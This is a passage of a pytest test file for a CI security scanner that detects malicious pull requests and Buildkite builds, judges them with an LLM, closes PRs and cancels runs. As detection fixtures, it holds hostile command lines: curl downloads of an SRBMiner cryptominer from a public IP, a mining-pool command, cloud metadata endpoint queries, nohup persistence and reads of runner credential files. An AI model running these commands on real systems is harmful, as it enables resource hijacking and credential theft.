"""Unit, lifecycle, failure-path, and replay tests for PR & Buildkite security."""

from __future__ import annotations

from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

from alerting.anthropic import AnthropicTransientError, JudgeVerdictResult
from alerting.commands import ScheduledCommand
from alerting.memory import InMemoryOutboxStore
from alerting.ports import AlertPath, DeliveryMode
from alerting.pr_security import (
    DEFAULT_WATCHED_REPOS,
    DIFF_LIMIT_BYTES,
    NEUTRAL_CLOSE_COMMENT,
    PR_SECURITY_COMMAND_TYPE,
    BuildkiteBuildSnapshot,
    BuildkiteJobSnapshot,
    BuildkiteSignalRecord,
    BuildkiteSignalSeverity,
    GitHubTransientError,
    HttpBuildkiteSecurityAdapter,
    HttpGitHubSecurityAdapter,
    PostgresPRSecurityStore,
    PRHeadRecord,
    PRSecurityScanner,
    PRSecurityVerdict,
    PullRequestSnapshot,
    RepoCapability,
    RiskGateDecision,
    WatchedRepo,
    changes_gha_runnable_files,
    evaluate_buildkite_build,
    evaluate_risk_gate,
    gather_watcher_facts,
    parse_watched_pipelines_env,
    parse_watched_repos_env,
    scan_red_flags,
    verify_pr_head,
)

T0 = datetime(2026, 12, 1, 18, 0, tzinfo=timezone.utc)


class FixedClock:
    def __init__(self, current: datetime = T0) -> None:
        self.current = current

    def now(self) -> datetime:
        return self.current


class FakeJudge:
    def __init__(self, responses: list[JudgeVerdictResult | Exception]) -> None:
        self._responses = list(responses)
        self.calls: list[tuple[str, str]] = []

    def judge(self, *, system_prompt: str, user_prompt: str) -> JudgeVerdictResult:
        self.calls.append((system_prompt, user_prompt))
        item = self._responses.pop(0)
        if isinstance(item, Exception):
            raise item
        return item


class FakeGitHub:
    def __init__(
        self,
        *,
        prs_by_repo: dict[str, list[PullRequestSnapshot]] | None = None,
        diffs: dict[tuple[str, str, str], str | None] | None = None,
        existing_paths: set[tuple[str, str, str]] | None = None,
        default_branch_commits: set[tuple[str, str]] | None = None,
        cancelled_runs_count: int = 2,
        fail_cancel_times: int = 0,
    ) -> None:
        self.prs_by_repo = prs_by_repo or {}
        self.diffs = diffs or {}
        self.existing_paths = existing_paths or set()
        self.default_branch_commits = default_branch_commits or set()
        self.cancelled_runs_count = cancelled_runs_count
        self.fail_cancel_times = fail_cancel_times
        self.current_head_override: dict[tuple[str, int], tuple[str, str]] = {}
        self.closed_prs: list[tuple[str, int, str]] = []
        self.cancelled_heads: list[tuple[str, str]] = []
        self.commit_checks: list[tuple[str, str]] = []

    def list_updated_prs(
        self, repo: str, *, since: datetime
    ) -> list[PullRequestSnapshot]:
        return [
            pr for pr in self.prs_by_repo.get(repo, []) if pr.updated_at >= since
        ]

    def read_compare_diff(
        self, repo: str, *, base_sha: str, head_sha: str
    ) -> str | None:
        return self.diffs.get((repo, base_sha, head_sha))

    def path_exists_at_ref(self, repo: str, *, ref: str, path: str) -> bool:
        return (repo, ref, path) in self.existing_paths

    def commit_on_default_branch(self, repo: str, *, commit_sha: str) -> bool:
        self.commit_checks.append((repo, commit_sha))
        return (repo, commit_sha) in self.default_branch_commits

    def get_current_pr_head(
        self, repo: str, *, pr_number: int
    ) -> tuple[str, str] | None:
        if (repo, pr_number) in self.current_head_override:
            return self.current_head_override[(repo, pr_number)]
        for pr in self.prs_by_repo.get(repo, []):
            if pr.number == pr_number:
                return pr.head_sha, pr.state
        return None

    def cancel_workflow_runs(self, repo: str, *, head_sha: str) -> int:
        self.cancelled_heads.append((repo, head_sha))
        if self.fail_cancel_times > 0:
            self.fail_cancel_times -= 1
            raise RuntimeError("transient GitHub cancel error")
        return self.cancelled_runs_count

    def close_pr(self, repo: str, *, pr_number: int, comment: str) -> None:
        self.closed_prs.append((repo, pr_number, comment))


class FakeBuildkite:
    def __init__(
        self,
        builds_by_pipeline: dict[str, list[BuildkiteBuildSnapshot]] | None = None,
    ) -> None:
        self.builds_by_pipeline = builds_by_pipeline or {}
        self.cancelled_builds: list[tuple[str, int]] = []

    def list_active_builds(
        self, pipeline_slug: str
    ) -> list[BuildkiteBuildSnapshot]:
        return list(self.builds_by_pipeline.get(pipeline_slug, []))

    def cancel_build(self, pipeline_slug: str, *, build_number: int) -> None:
        self.cancelled_builds.append((pipeline_slug, build_number))


class MemoryPRSecurityStore:
    def __init__(self) -> None:
        self.cursors: dict[str, datetime] = {}
        self.heads: dict[tuple[str, int, str], PRHeadRecord] = {}
        self.allowlist: dict[tuple[str, int], str] = {}
        self.bk_signals: dict[tuple[str, int], BuildkiteSignalRecord] = {}
        self.slack_ts_by_delivery: dict[str, str] = {}

    def get_cursor(self, cursor_key: str) -> datetime | None:
        return self.cursors.get(cursor_key)

    def set_cursor(self, cursor_key: str, *, value: datetime, now: datetime) -> None:
        self.cursors[cursor_key] = value

    def _hydrate_ts(self, record: PRHeadRecord) -> PRHeadRecord:
        if record.alert_delivery_id and record.alert_delivery_id in self.slack_ts_by_delivery:
            return PRHeadRecord(
                **{
                    **record.__dict__,
                    "alert_slack_ts": self.slack_ts_by_delivery[record.alert_delivery_id],
                }
            )
        return record

    def get_head(
        self, repo: str, pr_number: int, head_sha: str
    ) -> PRHeadRecord | None:
        rec = self.heads.get((repo, pr_number, head_sha))
        return self._hydrate_ts(rec) if rec is not None else None

    def get_latest_pr_alert(
        self, repo: str, pr_number: int
    ) -> PRHeadRecord | None:
        matches = [
            rec
            for rec in self.heads.values()
            if rec.repo == repo
            and rec.pr_number == pr_number
            and rec.verdict is PRSecurityVerdict.CONFIRMED_ATTACK
        ]
        if not matches:
            return None
        matches.sort(key=lambda r: r.evaluated_at or T0, reverse=True)
        return self._hydrate_ts(matches[0])

    def get_head_by_commit(self, commit_sha: str) -> PRHeadRecord | None:
        for rec in self.heads.values():
            if rec.head_sha == commit_sha:
                return self._hydrate_ts(rec)
        return None

    def save_head(self, record: PRHeadRecord, *, now: datetime) -> None:
        self.heads[(record.repo, record.pr_number, record.head_sha)] = record

    def list_pending_enforcement(self) -> list[PRHeadRecord]:
        return [
            self._hydrate_ts(rec)
            for rec in self.heads.values()
            if rec.verdict is PRSecurityVerdict.CONFIRMED_ATTACK
            and (rec.gha_cancel_pending or not rec.closed_pr)
        ]

    def is_allowlisted(self, repo: str, pr_number: int) -> bool:
        return (repo, pr_number) in self.allowlist

    def add_allowlist(
        self, repo: str, pr_number: int, *, reopened_by: str, now: datetime
    ) -> None:
        self.allowlist[(repo, pr_number)] = reopened_by

    def get_buildkite_signal(
        self, pipeline_slug: str, build_number: int
    ) -> BuildkiteSignalRecord | None:
        return self.bk_signals.get((pipeline_slug, build_number))

    def save_buildkite_signal(
        self, record: BuildkiteSignalRecord, *, now: datetime
    ) -> None:
        self.bk_signals[(record.pipeline_slug, record.build_number)] = record


def _pr(
    *,
    repo: str = "vllm-project/vllm",
    number: int = 71001,
    author: str = "newuser",
    author_association: str = "FIRST_TIME_CONTRIBUTOR",
    head_sha: str = "aaaa1111aaaa1111",
    base_sha: str = "bbbb2222bbbb2222",
    state: str = "OPEN",
    changed_files: tuple[str, ...] = ("vllm/engine.py",),
    files_truncated: bool = False,
    is_cross_repository: bool = True,
    updated_at: datetime = T0,
    reopened_by: str | None = None,
    reopened_by_association: str | None = None,
    merged_pr_count: int | None = None,
) -> PullRequestSnapshot:
    return PullRequestSnapshot(
        repo=repo,
        number=number,
        title="Test PR",
        url=f"https://github.com/{repo}/pull/{number}",
        state=state,
        updated_at=updated_at,
        author=author,
        author_association=author_association,
        head_sha=head_sha,
        base_sha=base_sha,
        is_cross_repository=is_cross_repository,
        changed_files=changed_files,
        files_truncated=files_truncated,
        merged_pr_count=merged_pr_count,
        reopened_by=reopened_by,
        reopened_by_association=reopened_by_association,
    )


# ---------------------------------------------------------------------------
# Risk Gate & Red Flag tests
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("assoc", ["OWNER", "MEMBER", "COLLABORATOR"])
def test_risk_gate_skips_trusted_associations(assoc: str) -> None:
    decision, _ = evaluate_risk_gate(
        _pr(author_association=assoc, changed_files=(".github/workflows/ci.yml",))
    )
    assert decision is RiskGateDecision.SKIP


def test_risk_gate_skips_same_repo_bot() -> None:
    decision, _ = evaluate_risk_gate(
        _pr(
            author="dependabot[bot]",
            author_association="CONTRIBUTOR",
            is_cross_repository=False,
            changed_files=(".github/workflows/ci.yml",),
        )
    )
    assert decision is RiskGateDecision.SKIP


@pytest.mark.parametrize("assoc", ["NONE", "FIRST_TIME_CONTRIBUTOR", "FIRST_TIMER"])
def test_risk_gate_scans_untrusted_authors_on_any_file(assoc: str) -> None:
    decision, _ = evaluate_risk_gate(
        _pr(author_association=assoc, changed_files=("docs/readme.md",))
    )
    assert decision is RiskGateDecision.SCAN


def test_risk_gate_skips_established_contributor_on_non_ci_files() -> None:
    decision, _ = evaluate_risk_gate(
        _pr(
            author_association="CONTRIBUTOR",
            changed_files=("vllm/model_executor/layers/moe.py", "tests/test_moe.py"),
        )
    )
    assert decision is RiskGateDecision.SKIP


@pytest.mark.parametrize(
    "path",
    [
        ".github/workflows/pre-commit.yml",
        ".github/actions/setup/action.yml",
        ".buildkite/test_areas/kernels.yaml",
        ".pre-commit-config.yaml",
        "tools/pre_commit/lint.py",
        "docker/Dockerfile.rocm",
    ],
)
def test_risk_gate_scans_established_contributor_on_ci_control_paths(path: str) -> None:
    decision, _ = evaluate_risk_gate(
        _pr(author_association="CONTRIBUTOR", changed_files=(path,))
    )
    assert decision is RiskGateDecision.SCAN


def test_risk_gate_scans_contributor_when_files_truncated_or_red_flag_present() -> None:
    d1, _ = evaluate_risk_gate(
        _pr(author_association="CONTRIBUTOR", files_truncated=True)
    )
    d2, _ = evaluate_risk_gate(
        _pr(author_association="CONTRIBUTOR", changed_files=("vllm/a.py",)),
        red_flags=("mining",),
    )
    assert d1 is RiskGateDecision.SCAN
    assert d2 is RiskGateDecision.SCAN


def test_red_flags_detect_added_lines_only_and_ignore_near_misses() -> None:
    # Removed/context lines never fire.
    removed_only = (
        "--- a/x.sh\n+++ b/x.sh\n"
        "-curl http://169.254.169.254/latest/meta-data\n"
        " srbminer --pool stratum+tcp://169.58.15.247:19100\n"
        "+echo hello\n"
    )
    assert scan_red_flags(removed_only) == ()

    # Bare setsid, version dotted numbers, loopback/private/RFC5737 doc IPs do NOT fire.
    benign_near_misses = (
        "+setsid bash -c '$1' &\n"
        "+zentorch_version = '2.14.0.1'\n"
        "+url = 'http://127.0.0.1:28028'\n"
        "+doc_ip = 'http://192.0.2.10:8000'\n"
        "+priv_ip = 'http://10.0.0.5:8080'\n"
        "+nvidia-smi --query-gpu=name\n"
    )
    assert scan_red_flags(benign_near_misses) == ()

    # Real attack signatures DO fire.
    attack = (
        "+curl -s http://169.58.15.247:19100/srbminer\n"
        "+curl http://169.254.169.254/latest/meta-data\n"
        "+nohup ./run.sh &\n"
        "+cat .credentials_rsaparams\n"
        "+# campaign_r249\n+nvidia-smi -L\n"
    )
    assert set(scan_red_flags(attack)) == {
        "cloud_metadata",
        "gpu_recon_campaign",
        "mining",
        "persistence",
        "public_bare_ip",
        "runner_secrets",
    }


def test_changes_gha_runnable_files_respects_vllm_allowlist_and_dotfiles() -> None:
    assert not changes_gha_runnable_files(
        _pr(changed_files=("vllm/engine.py", "tests/test_engine.py", "docs/a.md"))
    )
    assert changes_gha_runnable_files(
        _pr(changed_files=("vllm/.markdownlint-cli2.cjs",))
    )
    assert changes_gha_runnable_files(
        _pr(changed_files=("tools/pre_commit/check.py",))
    )
    assert changes_gha_runnable_files(
        _pr(changed_files=("vllm/engine.py",), files_truncated=True)
    )
    assert changes_gha_runnable_files(
        _pr(repo="vllm-project/ci-infra", changed_files=("buildkite/a.py",))
    )


# ---------------------------------------------------------------------------
# Stage-2 Verification & Context Enrichment
# ---------------------------------------------------------------------------


def test_verify_pr_head_empty_unreadable_oversized_and_red_flag_rules() -> None:
    gh = FakeGitHub()
    judge = FakeJudge([])

    # Empty diff -> benign without calling judge.
    v, _ = verify_pr_head(_pr(), diff_text="", red_flags=(), github=gh, judge=judge)
    assert v is PRSecurityVerdict.BENIGN
    assert not judge.calls

    # Unreadable diff -> needs_review without calling judge.
    v, _ = verify_pr_head(_pr(), diff_text=None, red_flags=(), github=gh, judge=judge)
    assert v is PRSecurityVerdict.NEEDS_REVIEW

    # Oversized clean diff -> needs_review; exact limit is NOT oversized.
    at_limit = "+" + ("a" * (DIFF_LIMIT_BYTES - 1))
    at_limit_judge = FakeJudge(
        [JudgeVerdictResult(verdict="benign", reason="At limit ok.", model="claude-opus-5-5")]
    )
    v, _ = verify_pr_head(_pr(), diff_text=at_limit, red_flags=(), github=gh, judge=at_limit_judge)
    assert v is PRSecurityVerdict.BENIGN

    huge = "+" + ("a" * (DIFF_LIMIT_BYTES + 10))
    v, _ = verify_pr_head(_pr(), diff_text=huge, red_flags=(), github=gh, judge=judge)
    assert v is PRSecurityVerdict.NEEDS_REVIEW

    # Oversized contributor diff with red flag -> needs_review (never auto-closed).
    v, _ = verify_pr_head(
        _pr(author_association="CONTRIBUTOR"),
        diff_text=huge,
        red_flags=("mining",),
        github=gh,
        judge=judge,
    )
    assert v is PRSecurityVerdict.NEEDS_REVIEW

    # Oversized untrusted diff with red flag -> needs_review (never auto-close without verification).
    v, _ = verify_pr_head(
        _pr(author_association="NONE"),
        diff_text=huge,
        red_flags=("mining",),
        github=gh,
        judge=judge,
    )
    assert v is PRSecurityVerdict.NEEDS_REVIEW

    # Contributor with red flag cannot be downgraded to benign by judge.
    contrib_judge = FakeJudge(
        [JudgeVerdictResult(verdict="benign", reason="looks fine", model="claude-opus-5-5")]
    )
    v, _ = verify_pr_head(
        _pr(author_association="CONTRIBUTOR"),
        diff_text="+nohup ./x &\n",
        red_flags=("persistence",),
        github=gh,
        judge=contrib_judge,
    )
    assert v is PRSecurityVerdict.NEEDS_REVIEW


def test_gather_watcher_facts_checks_allowlisted_upstream_and_gone_paths() -> None:
    sha1 = "a" * 40
    sha2 = "b" * 40
    gh = FakeGitHub(
        default_branch_commits={("pytorch/ao", sha1)},
        existing_paths=set(),
    )
    diff = (
        f"+curl -sL https://github.com/pytorch/ao/commit/{sha1}.patch | patch -p1\n"
        f"+pip install git+https://github.com/openucx/ucx.git@{sha2}\n"
        f"+curl -sL https://github.com/random-fork/ao/commit/{sha1}.patch | patch -p1\n"
        "-pytest tests/deleted_test.py\n"
    )
    facts = gather_watcher_facts(_pr(merged_pr_count=5), diff, gh)
    assert gh.commit_checks == [("pytorch/ao", sha1), ("openucx/ucx", sha2)]
    assert any("prior merged PRs" in f and "5" in f for f in facts)
    assert any("pytorch/ao@" in f and "ON default branch" in f for f in facts)
    assert any("openucx/ucx@" in f and "NOT on default branch" in f for f in facts)
    assert any("tests/deleted_test.py" in f and "already deleted" in f for f in facts)

    # More than MAX_UPSTREAM_CHECKS (3) upstream links skips lookups (DoS guard).
    many_gh = FakeGitHub()
    many_diff = "\n".join(
        f"+https://github.com/pytorch/ao/commit/{str(i) * 40}.patch" for i in range(4)
    )
    gather_watcher_facts(_pr(), many_diff, many_gh)
    assert many_gh.commit_checks == []


def test_evaluate_buildkite_build_covers_linked_head_timeout_and_trusted_boundaries() -> None:
    base_build = BuildkiteBuildSnapshot(
        pipeline_slug="vime-ci",
        build_number=3000,
        web_url="https://buildkite.com/vllm/vime-ci/builds/3000",
        state="running",
        commit_sha="ffff9999",
        branch="fork-pr",
        pull_request_repo="https://github.com/user/vime.git",
        pull_request_number=700,
        is_fork_pr=True,
        creator_trusted=False,
        created_at=T0,
    )
    confirmed_head = PRHeadRecord(
        repo="vllm-project/vime",
        pr_number=700,
        head_sha="ffff9999",
        base_sha="0000",
        author="attacker",
        author_association="NONE",
        risk_gate=RiskGateDecision.SCAN,
        verdict=PRSecurityVerdict.CONFIRMED_ATTACK,
        reason="confirmed",
    )
    assert (
        evaluate_buildkite_build(base_build, linked_head=confirmed_head)[0]
        is BuildkiteSignalSeverity.HARD_EVIDENCE
    )

    timeout_build = BuildkiteBuildSnapshot(
        **{
            **base_build.__dict__,
            "jobs": (BuildkiteJobSnapshot(job_id="j1", name="long", command="pytest", timeout_in_minutes=360),),
        }
    )
    assert (
        evaluate_buildkite_build(timeout_build, linked_head=None)[0]
        is BuildkiteSignalSeverity.HARD_EVIDENCE
    )

    # Just below fork thresholds (parallelism=9, timeout=359) -> NONE.
    below_build = BuildkiteBuildSnapshot(
        **{
            **base_build.__dict__,
            "jobs": (
                BuildkiteJobSnapshot(
                    job_id="j1", name="ok", command="pytest", parallelism=9, timeout_in_minutes=359
                ),
            ),
        }
    )
    assert (
        evaluate_buildkite_build(below_build, linked_head=None)[0]
        is BuildkiteSignalSeverity.NONE
    )

    # Trusted branch with red flag command or high parallelism -> SOFT_ANOMALY (never HARD_EVIDENCE).
    trusted_red = BuildkiteBuildSnapshot(
        **{
            **base_build.__dict__,
            "is_fork_pr": False,
            "creator_trusted": True,
            "jobs": (BuildkiteJobSnapshot(job_id="j1", name="x", command="curl http://169.254.169.254"),),
        }
    )
    assert (
        evaluate_buildkite_build(trusted_red, linked_head=None)[0]
        is BuildkiteSignalSeverity.SOFT_ANOMALY
    )


# ---------------------------------------------------------------------------
# End-to-End Scanner, Enforcement, Outage Hold, Alert Routing & Reopen Lifecycle
# ---------------------------------------------------------------------------


def test_confirmed_attack_enforces_on_writable_and_tags_action_needed_on_readonly() -> None:
    vllm_attack = _pr(
        repo="vllm-project/vllm",
        number=71098,
        head_sha="1111aaaa",
        changed_files=(".buildkite/test_areas/canary.yaml",),
    )
    vime_attack = _pr(
        repo="vllm-project/vime",
        number=612,
        head_sha="2222bbbb",
        changed_files=(".buildkite/pipeline.yml",),
    )
    gh = FakeGitHub(
        prs_by_repo={
            "vllm-project/vllm": [vllm_attack],
            "vllm-project/vime": [vime_attack],
        },
        diffs={
            ("vllm-project/vllm", vllm_attack.base_sha, vllm_attack.head_sha): "+srbminer --pool stratum+tcp://169.58.15.247:19100\n",
            ("vllm-project/vime", vime_attack.base_sha, vime_attack.head_sha): "+srbminer --pool stratum+tcp://169.58.15.247:19100\n",
        },
    )
    outbox = InMemoryOutboxStore()
    store = MemoryPRSecurityStore()
    scanner = PRSecurityScanner(
        github=gh,
        buildkite=FakeBuildkite(),
        judge=FakeJudge(
            [
                JudgeVerdictResult(verdict="confirmed_attack", reason="SRBMiner cryptominer.", model="claude-opus-5-5"),
                JudgeVerdictResult(verdict="confirmed_attack", reason="SRBMiner cryptominer.", model="claude-opus-5-5"),
            ]
        ),
        store=store,
        outbox=outbox,
        clock=FixedClock(),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(
            WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),
            WatchedRepo("vllm-project/vime", RepoCapability.ALERT_ONLY),
        ),
        watched_pipelines=(),
    )

    summary = scanner.handle_command(
        ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0)
    )

    assert summary.confirmed_attacks == 2
    assert summary.prs_closed == 1
    assert summary.gha_runs_cancelled == 2
    assert gh.closed_prs == [("vllm-project/vllm", 71098, NEUTRAL_CLOSE_COMMENT)]
    assert gh.cancelled_heads == [("vllm-project/vllm", "1111aaaa")]

    vllm_msg = outbox.get_outbox("pr_security:live:attack:vllm-project/vllm:71098:1111aaaa")
    vime_msg = outbox.get_outbox("pr_security:live:attack:vllm-project/vime:612:2222bbbb")
    assert vllm_msg is not None and vllm_msg.destination == "C_CI_ALERT"
    assert vllm_msg.alert_path is AlertPath.PR_SECURITY
    assert "🚨" in vllm_msg.payload["blocks"][0]["text"]["text"]
    assert vime_msg is not None and vime_msg.destination == "C_CI_ALERT"
    assert "[Action needed — read-only]" in vime_msg.payload["text"]


def test_needs_review_routes_only_to_quiet_review_channel_with_yellow_triangle() -> None:
    pr = _pr(number=70077, author_association="FIRST_TIME_CONTRIBUTOR")
    gh = FakeGitHub(
        prs_by_repo={"vllm-project/vllm": [pr]},
        diffs={("vllm-project/vllm", pr.base_sha, pr.head_sha): "+import os\n"},
    )
    outbox = InMemoryOutboxStore()
    scanner = PRSecurityScanner(
        github=gh,
        buildkite=FakeBuildkite(),
        judge=FakeJudge(
            [JudgeVerdictResult(verdict="needs_review", reason="Unverified crate.", model="claude-opus-5-5")]
        ),
        store=MemoryPRSecurityStore(),
        outbox=outbox,
        clock=FixedClock(),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=(),
    )

    summary = scanner.handle_command(
        ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0)
    )

    assert summary.needs_review == 1
    assert summary.prs_closed == 0
    assert gh.closed_prs == []
    assert gh.cancelled_heads == []
    msg = outbox.get_outbox(f"pr_security:live:review:vllm-project/vllm:70077:{pr.head_sha}")
    assert msg is not None
    assert msg.destination == "D_QUIET_REVIEW"
    assert "⚠️" in msg.payload["blocks"][0]["text"]["text"]


def test_anthropic_outage_holds_head_without_closing_or_advancing_cursor() -> None:
    pr = _pr(number=71002)
    gh = FakeGitHub(
        prs_by_repo={"vllm-project/vllm": [pr]},
        diffs={("vllm-project/vllm", pr.base_sha, pr.head_sha): "+print('hi')\n"},
    )
    store = MemoryPRSecurityStore()
    outbox = InMemoryOutboxStore()
    scanner = PRSecurityScanner(
        github=gh,
        buildkite=FakeBuildkite(),
        judge=FakeJudge([AnthropicTransientError("HTTP 503")]),
        store=store,
        outbox=outbox,
        clock=FixedClock(),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=(),
    )

    summary = scanner.handle_command(
        ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0)
    )

    assert summary.prs_held_on_outage == 1
    assert summary.prs_closed == 0
    assert gh.closed_prs == []
    assert store.get_head("vllm-project/vllm", 71002, pr.head_sha) is None
    # Initial lookback cursor is pinned so advancing clock >30 min still retries the held head.
    assert store.get_cursor("github:vllm-project/vllm") is not None


def test_codex_round1_regressions() -> None:
    """Covers Codex round-1 findings #2-#10 end-to-end."""
    import json as _json

    # #2: HttpGitHubSecurityAdapter resolves reopened_by_association for maintainer reopens.
    gh_adapter = HttpGitHubSecurityAdapter(token="tok")

    def fake_gh_req(method: str, url: str, **kwargs: object) -> tuple[int, bytes]:
        if url.endswith("/graphql"):
            return (
                200,
                _json.dumps(
                    {
                        "data": {
                            "repository": {
                                "pullRequests": {
                                    "pageInfo": {"hasNextPage": False, "endCursor": None},
                                    "nodes": [
                                        {
                                            "number": 71500,
                                            "title": "Reopened PR",
                                            "url": "https://github.com/vllm-project/vllm/pull/71500",
                                            "state": "OPEN",
                                            "updatedAt": T0.isoformat(),
                                            "authorAssociation": "NONE",
                                            "isCrossRepository": True,
                                            "headRefOid": "h1",
                                            "baseRefOid": "b1",
                                            "author": {"login": "ext"},
                                            "files": {"totalCount": 1, "nodes": [{"path": "vllm/a.py"}]},
                                            "timelineItems": {
                                                "nodes": [{"actor": {"login": "maint"}}]
                                            },
                                        }
                                    ],
                                }
                            }
                        }
                    }
                ).encode(),
            )
        if "/collaborators/maint/permission" in url:
            return 200, _json.dumps({"permission": "write"}).encode()
        return 404, b"{}"

    gh_adapter._request = fake_gh_req  # type: ignore[method-assign]
    prs = gh_adapter.list_updated_prs("vllm-project/vllm", since=T0 - timedelta(minutes=5))
    assert len(prs) == 1
    assert prs[0].reopened_by == "maint"
    assert prs[0].reopened_by_association == "COLLABORATOR"

    # #3 & #7: HttpBuildkiteSecurityAdapter marks same-repo PR builds trusted and
    # populates timeout_in_minutes + modifies_pipeline_yaml.
    bk_adapter = HttpBuildkiteSecurityAdapter(read_token="tok")

    def fake_bk_req(method: str, path: str, **kwargs: object) -> tuple[int, bytes]:
        return (
            200,
            _json.dumps(
                [
                    {
                        "number": 9001,
                        "web_url": "https://buildkite.com/vllm/ci/builds/9001",
                        "state": "running",
                        "commit": "abc123",
                        "branch": "maint-pr",
                        "created_at": T0.isoformat(),
                        "pull_request": {
                            "id": "71501",
                            "repository": "git@github.com:vllm-project/vllm.git",
                        },
                        "meta_data": {"changed_files": ".buildkite/pipeline.yml"},
                        "jobs": [
                            {
                                "type": "script",
                                "id": "j1",
                                "name": "step",
                                "command": "pytest",
                                "parallel_group_total": 10,
                                "timeout_in_minutes": 400,
                            }
                        ],
                    }
                ]
            ).encode(),
        )

    bk_adapter._request = fake_bk_req  # type: ignore[method-assign]
    bk_builds = bk_adapter.list_active_builds("ci")
    assert len(bk_builds) == 1
    assert bk_builds[0].creator_trusted is True
    assert bk_builds[0].jobs[0].timeout_in_minutes == 400
    assert (
        evaluate_buildkite_build(bk_builds[0], linked_head=None)[0]
        is BuildkiteSignalSeverity.SOFT_ANOMALY
    )

    # #4 & #5: Shadow-to-live transition + failed GHA cancel retry on next poll.
    attack_pr = _pr(
        number=71502,
        head_sha="bad502",
        changed_files=(".github/workflows/ci.yml",),
    )
    gh = FakeGitHub(
        prs_by_repo={"vllm-project/vllm": [attack_pr]},
        diffs={("vllm-project/vllm", attack_pr.base_sha, "bad502"): "+srbminer --pool stratum+tcp://169.58.15.247:19100\n"},
        fail_cancel_times=1,
    )
    store = MemoryPRSecurityStore()
    outbox = InMemoryOutboxStore()
    shadow_scanner = PRSecurityScanner(
        github=gh,
        buildkite=FakeBuildkite(),
        judge=FakeJudge(
            [JudgeVerdictResult(verdict="confirmed_attack", reason="SRBMiner.", model="claude-opus-5-5")]
        ),
        store=store,
        outbox=outbox,
        clock=FixedClock(),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.SHADOW,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=(),
    )
    shadow_scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    saved_shadow = store.get_head("vllm-project/vllm", 71502, "bad502")
    assert saved_shadow is not None
    assert saved_shadow.closed_pr is False
    assert saved_shadow.gha_cancel_pending is True

    # Flip to LIVE: first live poll fails GHA cancel (stays pending) but closes PR;
    # second live poll retries GHA cancel and clears gha_cancel_pending.
    live_scanner = PRSecurityScanner(
        github=gh,
        buildkite=FakeBuildkite(),
        judge=FakeJudge([]),
        store=store,
        outbox=outbox,
        clock=FixedClock(T0 + timedelta(minutes=2)),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(WatchedRepo("vllm-project/vllm", RepoCapability.ENFORCE),),
        watched_pipelines=(),
    )
    live_scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0 + timedelta(minutes=2)))
    assert len(gh.closed_prs) == 1
    assert len(gh.cancelled_heads) == 1
    assert store.get_head("vllm-project/vllm", 71502, "bad502").gha_cancel_pending is True  # type: ignore[union-attr]

    gh.prs_by_repo["vllm-project/vllm"] = [_pr(number=71502, head_sha="bad502", state="CLOSED", changed_files=(".github/workflows/ci.yml",), updated_at=T0 + timedelta(minutes=4))]
    live_scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0 + timedelta(minutes=4)))
    assert len(gh.cancelled_heads) == 2
    assert store.get_head("vllm-project/vllm", 71502, "bad502").gha_cancel_pending is False  # type: ignore[union-attr]

    # #6 & #4 (Buildkite escalation): older active build acquires hard flag later and gets cancelled.
    older_build_clean = BuildkiteBuildSnapshot(
        pipeline_slug="vime-ci",
        build_number=4000,
        web_url="https://buildkite.com/vllm/vime-ci/builds/4000",
        state="running",
        commit_sha="oldsha",
        branch="fork-pr",
        pull_request_repo="https://github.com/ext/vime.git",
        pull_request_number=701,
        is_fork_pr=True,
        creator_trusted=False,
        created_at=T0 - timedelta(hours=2),
        jobs=(BuildkiteJobSnapshot(job_id="j1", name="boot", command="buildkite-agent pipeline upload"),),
    )
    older_build_escalated = BuildkiteBuildSnapshot(
        **{
            **older_build_clean.__dict__,
            "jobs": (BuildkiteJobSnapshot(job_id="j2", name="mine", command="srbminer --pool stratum+tcp://169.58.15.247:19100"),),
        }
    )
    bk = FakeBuildkite(builds_by_pipeline={"vime-ci": [older_build_clean]})
    bk_scanner = PRSecurityScanner(
        github=FakeGitHub(),
        buildkite=bk,
        judge=FakeJudge([]),
        store=MemoryPRSecurityStore(),
        outbox=InMemoryOutboxStore(),
        clock=FixedClock(),
        alert_channel="C_CI_ALERT",
        review_channel="D_QUIET_REVIEW",
        delivery_mode=DeliveryMode.LIVE,
        watched_repos=(),
        watched_pipelines=("vime-ci",),
        can_cancel_buildkite=True,
    )
    bk_scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0))
    assert bk.cancelled_builds == []
    bk.builds_by_pipeline["vime-ci"] = [older_build_escalated]
    bk_scanner.handle_command(ScheduledCommand(command_type=PR_SECURITY_COMMAND_TYPE, target_time=T0 + timedelta(minutes=2)))
    assert bk.cancelled_builds == [("vime-ci", 4000)]

    # #8: Contributor non-CI PR containing hard red flag (`nohup`) IS scanned, not skipped.
    contrib_pr = _pr(
        number=71503,
        author_association="CONTRIBUTOR",
        head_sha="contrib1",
        changed_files=("vllm/engine.py",),
    )
    gh_contrib = FakeGitHub(
        prs_by_repo={"vllm-project/vllm": [contrib_pr]},
        diffs={("vllm-project/vllm", contrib_pr.base_sha, "contrib1"): "+nohup ./bg.sh &\n"},
    )
    contrib_judge = FakeJudge(
